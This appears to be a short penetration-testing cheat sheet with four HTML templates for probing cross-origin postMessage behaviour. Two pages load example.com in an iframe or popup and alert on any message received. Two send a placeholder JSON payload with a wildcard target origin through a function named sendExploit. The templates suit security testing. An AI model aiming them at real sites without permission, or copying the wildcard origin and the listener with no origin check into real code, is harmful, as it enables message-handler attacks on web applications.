
### Iframe site and receive message from it
```html
<html>
<body>
<script>
    function recvMessage(event){
        msg  = "Message from : " + event.origin;
        msg += "\nContaining : " + JSON.stringify(event.data);
        alert(msg);
    }
    window.addEventListener("message", recvMessage);
</script>
<iframe src="https://www.example.com/"></iframe>
</body>
</html>
```

### Iframe site and send message to it
```html
<html>
<body>
<iframe src="https://www.example.com/"></iframe>
<script>
    function sendExploit() {
        payload = {"key1":"val1","key2":"val2"};
        target.postMessage(JSON.stringify(payload),"*");
        console.log("sended!")
    }
    var target = document.getElementsByTagName("iframe")[0].contentWindow;
    setTimeout(sendExploit,3000); // wait 3 seconds to allow the page to load
</script>
</body>
</html>
```

### Open site and receive a message from it
```html
<html>
<body>
<script>
    function recvMessage(event){
        msg  = "Message from : " + event.origin;
        msg += "\nContaining : " + JSON.stringify(event.data);
        alert(msg);
    }
    window.addEventListener("message", recvMessage);
    target = window.open("https://www.example.com/");
</script>
</body>
</html>
```

### Open site and send a message to it
```html
<html>
<script>
    target = window.open("https://www.example.com/");
    function sendExploit() {
        payload = {"key1":"val1","key2":"val2"};
        target.postMessage(JSON.stringify(payload),"*");
    }
    // wait 3 seconds to allow the page to load
    setTimeout(sendExploit,3000);
</script>
</html>
```
